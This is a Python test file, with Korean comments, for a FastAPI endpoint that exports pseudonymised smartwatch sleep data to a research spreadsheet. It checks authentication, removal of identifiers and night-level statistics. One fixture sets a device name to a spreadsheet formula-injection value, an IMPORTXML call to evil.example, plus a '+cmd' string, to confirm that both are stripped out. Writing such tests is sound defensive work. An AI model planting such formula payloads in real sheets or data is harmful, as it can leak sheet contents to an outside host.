"""워치 수면 모니터링 시트 주소(/api/sheet-sync/wearable) 테스트."""
from datetime import date, datetime, timezone

import pytest
from fastapi.testclient import TestClient
from sqlalchemy import create_engine
from sqlalchemy.orm import sessionmaker
from sqlalchemy.pool import StaticPool

from app.core.config import get_settings
from app.core.database import Base, get_db
from app.main import app
from app.models.daily_sleep import DailySleep
from app.models.site import UserSite
from app.models.sleep_reference import SleepReferenceSession
from app.models.step_reference import StepReferenceDay
from app.models.user import User
from app.services.research_id import research_id

TOKEN = "w" * 40
URL = "/api/sheet-sync/wearable"


class _FixedDatetime(datetime):
    @classmethod
    def now(cls, tz=None):
        # KST 2026-12-31 12:00
        return datetime(2026, 12, 31, 3, 0, tzinfo=timezone.utc).astimezone(tz)


def _utc(y, m, d, h, mi=0):
    return datetime(y, m, d, h, mi, tzinfo=timezone.utc)


@pytest.fixture
def ctx(monkeypatch):
    engine = create_engine(
        "sqlite://", connect_args={"check_same_thread": False}, poolclass=StaticPool
    )
    Base.metadata.create_all(
        engine,
        tables=[
            User.__table__, UserSite.__table__, DailySleep.__table__,
            SleepReferenceSession.__table__, StepReferenceDay.__table__,
        ],
    )
    monkeypatch.setattr(get_settings(), "sheet_sync_wearable_token", TOKEN)
    monkeypatch.setattr("app.routers.sheet_sync_wearable.datetime", _FixedDatetime)
    Session = sessionmaker(bind=engine)
    with Session() as s:
        fresh = User(user_id="alice", nickname="앨리스", email="a@example.com", password_hash="x",
                     last_platform="android")
        stale = User(user_id="bob", nickname="밥", password_hash="x", last_platform="ios")
        site = User(user_id="site_member", password_hash="x")
        gone = User(user_id="deleted#9", password_hash=None,
                    deleted_at=datetime(2026, 12, 1, tzinfo=timezone.utc))
        steps_only = User(user_id="carol", password_hash="x")
        s.add_all([fresh, stale, site, gone, steps_only])
        s.commit()
        s.add(UserSite(user_id=site.id, site_code="ssg"))
        s.add_all(
            [
                # 앨리스: 어젯밤(기상 12-31) 단계 있는 워치 기록 + 같은 밤 폰 측정
                SleepReferenceSession(
                    user_id=fresh.id, day=date(2026, 12, 31),
                    start_at=_utc(2026, 12, 30, 14), end_at=_utc(2026, 12, 30, 21),  # KST 23:00~06:00
                    source_name="com.sec.android.app.shealth", device_type="watch",
                    stages=[
                        {"s": 0, "e": 3600, "st": "light"},
                        {"s": 3600, "e": 7200, "st": "deep"},
                        {"s": 7200, "e": 9000, "st": "rem"},
                        {"s": 9000, "e": 9600, "st": "awake"},
                    ],
                ),
                DailySleep(user_id=fresh.id, day=date(2026, 12, 31), asleep_minutes=400,
                           source="phone_mic"),
                # 밥: 12-27 이 마지막, 단계 없는 기록 → 끊긴 지 4일 → 확인 필요
                SleepReferenceSession(
                    user_id=stale.id, day=date(2026, 12, 27),
                    start_at=_utc(2026, 12, 26, 15), end_at=_utc(2026, 12, 26, 21),
                    source_name="com.apple.health.ABC", device_type="watch", stages=[],
                ),
                # 기관 회원·탈퇴 회원 기록은 나오면 안 된다
                SleepReferenceSession(
                    user_id=site.id, day=date(2026, 12, 31),
                    start_at=_utc(2026, 12, 30, 15), end_at=_utc(2026, 12, 30, 21), stages=[],
                ),
                SleepReferenceSession(
                    user_id=gone.id, day=date(2026, 12, 31),
                    start_at=_utc(2026, 12, 30, 15), end_at=_utc(2026, 12, 30, 21), stages=[],
                ),
                StepReferenceDay(user_id=steps_only.id, day=date(2026, 12, 30), steps=5000,
                                 source="health_connect"),
            ]
        )
        s.commit()
        ids = {"fresh": fresh.id, "stale": stale.id, "steps_only": steps_only.id,
               "site": site.id, "gone": gone.id}
        app.dependency_overrides[get_db] = lambda: s
        try:
            yield TestClient(app), ids
        finally:
            app.dependency_overrides.clear()


def _table(rows):
    header, *body = rows
    return [dict(zip(header, r)) for r in body]


def test_requires_own_token(ctx, monkeypatch):
    client, _ = ctx
    assert client.get(URL).status_code == 401
    # 운영팀 시트 토큰으로는 열리지 않는다
    monkeypatch.setattr(get_settings(), "sheet_sync_token", "t" * 40)
    assert client.get(URL, headers={"X-Sync-Token": "t" * 40}).status_code == 401


def test_disabled_when_token_not_configured(ctx, monkeypatch):
    client, _ = ctx
    monkeypatch.setattr(get_settings(), "sheet_sync_wearable_token", None)
    assert client.get(URL, headers={"X-Sync-Token": TOKEN}).status_code == 404


def test_no_personal_identifiers_and_excludes_site_and_deleted(ctx):
    client, ids = ctx
    res = client.get(URL, headers={"X-Sync-Token": TOKEN})
    assert res.status_code == 200
    text = res.text
    for leaked in ("alice", "앨리스", "a@example.com", "bob", "밥", "site_member", "deleted#9", "carol"):
        assert leaked not in text
    seen = {r["연구 ID"] for r in _table(res.json()["participants"])}
    assert seen == {research_id(ids['fresh']), research_id(ids['stale']), research_id(ids['steps_only'])}
    assert research_id(ids['site']) not in text and research_id(ids['gone']) not in text


def test_participant_status_and_pairing(ctx):
    client, ids = ctx
    rows = {r["연구 ID"]: r for r in _table(client.get(URL, headers={"X-Sync-Token": TOKEN}).json()["participants"])}
    a = rows[research_id(ids['fresh'])]
    assert a["기기"] == "안드로이드"
    assert a["워치 기록 출처"] == "삼성 헬스"
    assert a["상태"] == "정상" and a["끊긴 일수"] == 0
    assert a["최근 7일 워치 수면 밤 수"] == 1 and a["최근 7일 같은 밤 폰 측정 수"] == 1
    assert a["단계 있는 기록 비율(%)"] == 100

    b = rows[research_id(ids['stale'])]
    assert b["기기"] == "아이폰" and b["워치 기록 출처"] == "애플 건강"
    assert b["상태"] == "확인 필요" and b["끊긴 일수"] == 4
    assert b["단계 있는 기록 비율(%)"] == 0

    c = rows[research_id(ids['steps_only'])]
    assert c["상태"] == "수면 기록 없음" and c["마지막 워치 걸음 기록일"] == "2026-12-30"


def test_participants_sorted_longest_gap_first(ctx):
    client, ids = ctx
    order = [r["연구 ID"] for r in _table(client.get(URL, headers={"X-Sync-Token": TOKEN}).json()["participants"])]
    assert order == [research_id(ids['steps_only']), research_id(ids['stale']), research_id(ids['fresh'])]


def test_nights_have_stage_minutes_and_phone_match(ctx):
    client, ids = ctx
    nights = _table(client.get(URL, headers={"X-Sync-Token": TOKEN}).json()["nights"])
    assert len(nights) == 2
    a = next(n for n in nights if n["연구 ID"] == research_id(ids['fresh']))
    assert a["잠든 시각"] == "2026-12-30 23:00" and a["일어난 시각"] == "2026-12-31 06:00"
    assert (a["워치 수면시간(분)"], a["깊은 수면(분)"], a["얕은 수면(분)"], a["렘수면(분)"], a["깬 시간(분)"]) == (150, 60, 60, 30, 10)
    assert a["단계 있음"] == "예" and a["같은 밤 폰 측정"] == "예" and a["폰 수면시간(분)"] == 400
    b = next(n for n in nights if n["연구 ID"] == research_id(ids['stale']))
    assert b["워치 수면시간(분)"] == 360 and b["단계 있음"] == "아니요" and b["같은 밤 폰 측정"] == "아니요"
    assert "stages" not in client.get(URL, headers={"X-Sync-Token": TOKEN}).text


def test_daily_summary_last_30_days(ctx):
    client, _ = ctx
    daily = _table(client.get(URL, headers={"X-Sync-Token": TOKEN}).json()["daily"])
    assert len(daily) == 30
    today = daily[0]
    assert today["날짜(기상일)"] == "2026-12-31"
    assert today["워치 수면 기록이 온 사람 수"] == 1 and today["폰·워치 같은 밤 수"] == 1
    d27 = next(r for r in daily if r["날짜(기상일)"] == "2026-12-27")
    assert d27["단계 없는 기록 수"] == 1
    d30 = next(r for r in daily if r["날짜(기상일)"] == "2026-12-30")
    assert d30["워치 걸음 기록이 온 사람 수"] == 1


def test_research_id_is_not_the_database_number(ctx):
    _, ids = ctx
    rid = research_id(ids["fresh"])
    assert rid.startswith("P") and len(rid) == 9
    assert rid != f"P{ids['fresh']:04d}"
    assert research_id(ids["fresh"]) == rid  # 같은 회원은 언제나 같은 ID
    assert research_id(ids["stale"]) != rid


def test_device_strings_cannot_become_sheet_formulas_and_bad_rows_do_not_break(ctx):
    client, ids = ctx
    db = app.dependency_overrides[get_db]()
    db.add_all(
        [
            SleepReferenceSession(
                user_id=ids["fresh"], day=date(2026, 12, 29),
                start_at=_utc(2026, 12, 28, 14), end_at=_utc(2026, 12, 28, 21),
                source_name='=IMPORTXML("https://evil.example","//a")', device_type="+cmd",
                stages=[{"s": 0}],  # 모양이 깨진 단계 목록
            ),
            SleepReferenceSession(
                user_id=ids["fresh"], day=date(2026, 12, 28),
                start_at=datetime(9999, 12, 31, 23, 0, tzinfo=timezone.utc),  # KST 로 바꾸면 넘치는 시각
                end_at=_utc(2026, 12, 27, 21), source_name="com.example.ok", device_type="ring",
                stages=[{"s": 0, "e": 600, "st": "light"}],
            ),
        ]
    )
    db.commit()
    res = client.get(URL, headers={"X-Sync-Token": TOKEN})
    assert res.status_code == 200
    assert "IMPORTXML" not in res.text and "+cmd" not in res.text
    nights = {n["기상일"]: n for n in _table(res.json()["nights"])}
    bad = nights["2026-12-29"]
    assert bad["워치 기록 출처"] == "기타" and bad["기기 종류"] == "기타"
    assert bad["워치 수면시간(분)"] == 0 and bad["단계 있음"] == "아니요"
    odd = nights["2026-12-28"]
    assert odd["잠든 시각"] == "" and odd["워치 기록 출처"] == "com.example.ok" and odd["기기 종류"] == "ring"
